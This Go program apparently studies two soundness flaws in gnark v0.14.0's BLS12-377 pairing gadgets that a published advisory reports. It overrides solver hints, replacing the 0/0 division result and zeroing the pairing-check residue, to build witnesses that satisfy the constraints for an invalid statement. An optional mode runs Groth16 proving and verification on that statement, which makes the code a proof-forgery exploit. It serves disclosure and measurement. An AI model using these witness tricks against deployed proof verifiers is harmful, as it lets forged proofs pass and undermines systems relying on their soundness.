// Advisory gadgets on gnark's native BLS12-377 pairing (gnark v0.14.0, R1CS over the BW6-761
// scalar field), from GHSA-3mvx-pp85-pm65:
//
//	item 9  Miller loop with Q = (0,0): every line slope is DivUnchecked(0, 0), so the hint output
//	        is the only thing fixing it. Query: P, Q conditioned, the pairing value as target.
//	        Witnesses: the library's own hint (0/0 -> 0) and the same circuit with the division
//	        hint returning 1 on 0/0. Both satisfy every constraint for the same (P, Q).
//	item 7  PairingCheck never constrains the residue witness to be non-zero; the all-zero hint
//	        output satisfies the final check for any P, Q. Query: P, Q conditioned (no outputs).
//	        Witnesses: honest on a valid statement, honest and zeroed on an invalid one.
//
// Each case writes one JSON export in the study's format (analyze.py reads it). A case whose
// witness does not solve is reported and not exported: that is itself a measurement.
package main

import (
	"encoding/json"
	"fmt"
	"math/big"
	"os"
	"path/filepath"
	"runtime"
	"time"

	"github.com/consensys/gnark-crypto/ecc"
	bls12377 "github.com/consensys/gnark-crypto/ecc/bls12-377"
	"github.com/consensys/gnark-crypto/ecc/bw6-761/fr"
	"github.com/consensys/gnark/backend"
	"github.com/consensys/gnark/backend/groth16"
	"github.com/consensys/gnark/constraint"
	csbw6 "github.com/consensys/gnark/constraint/bw6-761"
	"github.com/consensys/gnark/constraint/solver"
	"github.com/consensys/gnark/frontend"
	"github.com/consensys/gnark/frontend/cs/r1cs"
	"github.com/consensys/gnark/std/algebra/native/fields_bls12377"
	sw "github.com/consensys/gnark/std/algebra/native/sw_bls12377"
)

const gnarkVersion = "v0.14.0"

// ---- circuits ----------------------------------------------------------------------------

func gtVars(e sw.GT) []frontend.Variable {
	return []frontend.Variable{
		e.C0.B0.A0, e.C0.B0.A1, e.C0.B1.A0, e.C0.B1.A1, e.C0.B2.A0, e.C0.B2.A1,
		e.C1.B0.A0, e.C1.B0.A1, e.C1.B1.A0, e.C1.B1.A1, e.C1.B2.A0, e.C1.B2.A1,
	}
}

func gtFromBig(v []*big.Int) sw.GT {
	var e sw.GT
	e.C0.B0.A0, e.C0.B0.A1, e.C0.B1.A0, e.C0.B1.A1, e.C0.B2.A0, e.C0.B2.A1 = v[0], v[1], v[2], v[3], v[4], v[5]
	e.C1.B0.A0, e.C1.B0.A1, e.C1.B1.A0, e.C1.B1.A1, e.C1.B2.A0, e.C1.B2.A1 = v[6], v[7], v[8], v[9], v[10], v[11]
	return e
}

// pairSpy computes Pair(P, Q) and hands the twelve coordinates to a recording hint, so the value
// a given witness strategy produces can be read back before the asserting circuit is solved.
type pairSpy struct {
	P sw.G1Affine `gnark:",public"`
	Q sw.G2Affine `gnark:",public"`
}

var spied []*big.Int

func spyHint(_ *big.Int, in, out []*big.Int) error {
	spied = make([]*big.Int, len(in))
	for i, x := range in {
		spied[i] = new(big.Int).Set(x)
	}
	out[0].SetInt64(0)
	return nil
}

func (c *pairSpy) Define(api frontend.API) error {
	res, err := sw.Pair(api, []sw.G1Affine{c.P}, []sw.G2Affine{c.Q})
	if err != nil {
		return err
	}
	_, err = api.Compiler().NewHint(spyHint, 1, gtVars(res)...)
	return err
}

// pairOut declares the pairing value as a public output Res (the target of the query).
type pairOut struct {
	P   sw.G1Affine `gnark:",public"`
	Q   sw.G2Affine `gnark:",public"`
	Res sw.GT       `gnark:",public"`
}

func (c *pairOut) Define(api frontend.API) error {
	res, err := sw.Pair(api, []sw.G1Affine{c.P}, []sw.G2Affine{c.Q})
	if err != nil {
		return err
	}
	res.AssertIsEqual(api, c.Res)
	return nil
}

// check2 is a two-pair PairingCheck: e(P1,Q1)·e(P2,Q2) == 1.
type check2 struct {
	P1, P2 sw.G1Affine `gnark:",public"`
	Q1, Q2 sw.G2Affine `gnark:",public"`
}

func (c *check2) Define(api frontend.API) error {
	return sw.PairingCheck(api, []sw.G1Affine{c.P1, c.P2}, []sw.G2Affine{c.Q1, c.Q2})
}

// ---- hint overrides ----------------------------------------------------------------------

var (
	divE2ID        = solver.GetHintID(fields_bls12377.GetHints()[0]) // divE2Hint
	pairingCheckID = solver.GetHintID(sw.GetHints()[5])              // pairingCheckHint
)

// div00One is divE2Hint except that 0/0 returns 1 instead of 0.
func div00One(_ *big.Int, in, out []*big.Int) error {
	var a, b, c bls12377.E2
	a.A0.SetBigInt(in[0])
	a.A1.SetBigInt(in[1])
	b.A0.SetBigInt(in[2])
	b.A1.SetBigInt(in[3])
	if b.IsZero() && a.IsZero() {
		out[0].SetInt64(1)
		out[1].SetInt64(0)
		return nil
	}
	c.Inverse(&b).Mul(&c, &a)
	c.A0.BigInt(out[0])
	c.A1.BigInt(out[1])
	return nil
}

func zeroAll(_ *big.Int, _ []*big.Int, out []*big.Int) error {
	for _, o := range out {
		o.SetInt64(0)
	}
	return nil
}

// ---- export ------------------------------------------------------------------------------

type Term struct {
	Wire  int    `json:"wire"`
	Coeff string `json:"coefficient"`
}
type Row struct {
	L []Term `json:"l"`
	R []Term `json:"r"`
	O []Term `json:"o"`
}
type Export struct {
	Name           string   `json:"name"`
	Source         string   `json:"source"`
	Scope          string   `json:"scope"`
	GoVersion      string   `json:"go_version"`
	Gnark          string   `json:"gnark"`
	Prime          string   `json:"prime"`
	Names          []string `json:"names"`
	Values         []string `json:"values"`
	Fixed          []int    `json:"fixed"`
	Targets        []int    `json:"targets"`
	Rows           []Row    `json:"rows"`
	Public         []string `json:"public_names"`
	Secret         []string `json:"secret_names"`
	Solved         bool     `json:"gnark_solve_passed"`
	CompileSeconds float64  `json:"compile_seconds"`
	SolveSeconds   float64  `json:"solve_seconds"`
}

var field = ecc.BW6_761.ScalarField()

func compile(c frontend.Circuit) (*csbw6.R1CS, float64) {
	t := time.Now()
	ccs, err := frontend.Compile(field, r1cs.NewBuilder, c)
	if err != nil {
		panic(err)
	}
	return ccs.(*csbw6.R1CS), time.Since(t).Seconds()
}

// export solves `assign` on `sys` and writes the JSON; isTarget picks the target public wires,
// every other public wire (the constant one included) is conditioned.
func export(name, source, scope string, sys *csbw6.R1CS, compileS float64, assign frontend.Circuit,
	isTarget func(string) bool, opts ...solver.Option) error {
	w, err := frontend.NewWitness(assign, field)
	if err != nil {
		return err
	}
	t := time.Now()
	raw, err := sys.Solve(w, opts...)
	if err != nil {
		return fmt.Errorf("solve: %w", err)
	}
	sol := raw.(*csbw6.R1CSSolution)
	e := Export{Name: name, Source: source, Scope: scope, GoVersion: runtime.Version(), Gnark: gnarkVersion,
		Prime: fr.Modulus().String(), Public: sys.Public, Secret: sys.Secret, Solved: true,
		CompileSeconds: compileS, SolveSeconds: time.Since(t).Seconds(), Targets: []int{}}
	for i := range sol.W {
		var v big.Int
		sol.W[i].BigInt(&v)
		e.Values = append(e.Values, v.String())
		nm := fmt.Sprintf("internal_%d", i)
		if i < len(sys.Public) {
			nm = sys.Public[i]
			if isTarget(nm) {
				e.Targets = append(e.Targets, i)
			} else {
				e.Fixed = append(e.Fixed, i)
			}
		} else if i < len(sys.Public)+len(sys.Secret) {
			nm = sys.Secret[i-len(sys.Public)]
		}
		e.Names = append(e.Names, nm)
	}
	terms := func(le constraint.LinearExpression) []Term {
		out := []Term{}
		for _, t := range le {
			idx := t.WireID()
			if t.IsConstant() {
				idx = -1
			}
			out = append(out, Term{Wire: idx, Coeff: sys.ToBigInt(sys.GetCoefficient(t.CoeffID())).String()})
		}
		return out
	}
	for _, r := range sys.GetR1Cs() {
		e.Rows = append(e.Rows, Row{terms(r.L), terms(r.R), terms(r.O)})
	}
	data, err := json.Marshal(e)
	if err != nil {
		return err
	}
	dir := os.Getenv("ADVISORY_EXPORT_DIR")
	if dir == "" {
		dir = "exports-advisory-bls12377"
	}
	if err := os.MkdirAll(dir, 0o755); err != nil {
		return err
	}
	if err := os.WriteFile(filepath.Join(dir, name+".json"), append(data, '\n'), 0o644); err != nil {
		return err
	}
	fmt.Printf("EXPORTED %s: constraints=%d wires=%d fixed=%d targets=%d\n", name, len(e.Rows), len(e.Values), len(e.Fixed), len(e.Targets))
	return nil
}

// prove runs Groth16 setup, prove and verify on the unmodified circuit at deployed semantics:
// gnark computes any commitment itself, and only the hints named in opts are overridden.
func prove(name string, curve ecc.ID, circuit, assign frontend.Circuit, opts ...solver.Option) {
	f := curve.ScalarField()
	sys, err := frontend.Compile(f, r1cs.NewBuilder, circuit)
	if err != nil {
		fmt.Printf("PROVE %s: compile error: %v\n", name, err)
		return
	}
	pk, vk, err := groth16.Setup(sys)
	if err != nil {
		fmt.Printf("PROVE %s: setup error: %v\n", name, err)
		return
	}
	full, err := frontend.NewWitness(assign, f)
	if err != nil {
		fmt.Printf("PROVE %s: witness error: %v\n", name, err)
		return
	}
	proof, err := groth16.Prove(sys, pk, full, backend.WithSolverOptions(opts...))
	if err != nil {
		fmt.Printf("PROVE %s: prove REJECTED: %.140s\n", name, err.Error())
		return
	}
	public, _ := full.Public()
	fmt.Printf("PROVE %s: proof produced, verify error=%v\n", name, groth16.Verify(proof, vk, public))
}

func report(name string, err error) {
	if err != nil {
		fmt.Printf("NOT SOLVED %s: %v\n", name, err)
	}
}

func isRes(n string) bool { return len(n) >= 3 && n[:3] == "Res" }
func never(string) bool   { return false }

func main() {
	_, _, g1, g2 := bls12377.Generators()
	var p bls12377.G1Affine
	p.ScalarMultiplication(&g1, big.NewInt(12345))

	// item 9: Pair(P, O) with O encoded as (0,0)
	src9 := "gnark v0.14.0 std/algebra/native/sw_bls12377 Pair, Q = (0,0) (GHSA-3mvx-pp85-pm65 item 9)"
	P, Q := sw.NewG1Affine(p), sw.NewG2Affine(bls12377.G2Affine{})
	spySys, _ := compile(&pairSpy{})
	outSys, cs := compile(&pairOut{})
	if len(os.Args) > 1 && os.Args[1] == "generic" {
		// one honest witness at an ordinary point, Q = [54321]G2: the full-rank witness from which
		// rank_drop_locus.py computes the degeneracy locus of the same compiled relation
		var qg bls12377.G2Affine
		qg.ScalarMultiplication(&g2, big.NewInt(54321))
		Qg := sw.NewG2Affine(qg)
		srcG := "gnark v0.14.0 std/algebra/native/sw_bls12377 Pair, Q = [54321]G2 (generic witness)"
		spied = nil
		w, _ := frontend.NewWitness(&pairSpy{P: P, Q: Qg}, field)
		if _, err := spySys.Solve(w, solver.WithHints(spyHint)); err != nil || spied == nil {
			report("item9-generic-honest (value)", err)
			return
		}
		report("item9-generic-honest", export("item9-generic-honest", srcG,
			"P, Q conditioned; Res = Pair(P,Q) target", outSys, cs,
			&pairOut{P: P, Q: Qg, Res: gtFromBig(spied)}, isRes))
		return
	}
	strategies := []struct {
		name string
		opts []solver.Option
	}{
		{"item9-honest", nil},
		{"item9-div00-one", []solver.Option{solver.OverrideHint(divE2ID, div00One)}},
	}
	for _, s := range strategies {
		spied = nil
		w, _ := frontend.NewWitness(&pairSpy{P: P, Q: Q}, field)
		spyOpts := append([]solver.Option{solver.WithHints(spyHint)}, s.opts...)
		if _, err := spySys.Solve(w, spyOpts...); err != nil || spied == nil {
			report(s.name+" (value)", err)
			continue
		}
		fmt.Printf("%s: pairing value C0.B0.A0=%s (one: %v)\n", s.name, spied[0], spied[0].Cmp(big.NewInt(1)) == 0)
		report(s.name, export(s.name, src9, "P, Q conditioned; Res = Pair(P,Q) target", outSys, cs,
			&pairOut{P: P, Q: Q, Res: gtFromBig(spied)}, isRes, s.opts...))
		if len(os.Args) > 1 && os.Args[1] == "prove" {
			prove(s.name, ecc.BW6_761, &pairOut{}, &pairOut{P: P, Q: Q, Res: gtFromBig(spied)}, s.opts...)
		}
	}

	// item 7: PairingCheck with a zero residue witness
	src7 := "gnark v0.14.0 std/algebra/native/sw_bls12377 PairingCheck (GHSA-3mvx-pp85-pm65 item 7)"
	chkSys, cc := compile(&check2{})
	g2a := sw.NewG2Affine(g2)
	// valid: e([a]G1, G2)·e(−G1, [a]G2) = 1, with a Miller-loop product that is not 1 before the
	// final exponentiation (P2 = −P1 with equal Q would make it exactly 1, a degenerate witness).
	var aG2 bls12377.G2Affine
	aG2.ScalarMultiplication(&g2, big.NewInt(12345))
	var negG1 bls12377.G1Affine
	negG1.Neg(&g1)
	valid := &check2{P1: sw.NewG1Affine(p), P2: sw.NewG1Affine(negG1), Q1: sw.NewG2Affine(g2), Q2: sw.NewG2Affine(aG2)}
	invalid := &check2{P1: sw.NewG1Affine(p), P2: sw.NewG1Affine(p), Q1: g2a, Q2: sw.NewG2Affine(g2)}
	zero := []solver.Option{solver.OverrideHint(pairingCheckID, zeroAll)}
	report("item7-valid-honest", export("item7-valid-honest", src7, "P, Q conditioned; valid statement", chkSys, cc, valid, never))
	report("item7-valid-zero", export("item7-valid-zero", src7, "P, Q conditioned; valid statement", chkSys, cc, valid, never, zero...))
	report("item7-invalid-honest", export("item7-invalid-honest", src7, "P, Q conditioned; invalid statement", chkSys, cc, invalid, never))
	report("item7-invalid-zero", export("item7-invalid-zero", src7, "P, Q conditioned; invalid statement", chkSys, cc, invalid, never, zero...))
	if len(os.Args) > 1 && os.Args[1] == "prove" {
		prove("item7-invalid-honest", ecc.BW6_761, &check2{}, invalid)
		prove("item7-invalid-zero", ecc.BW6_761, &check2{}, invalid, zero...)
	}
}
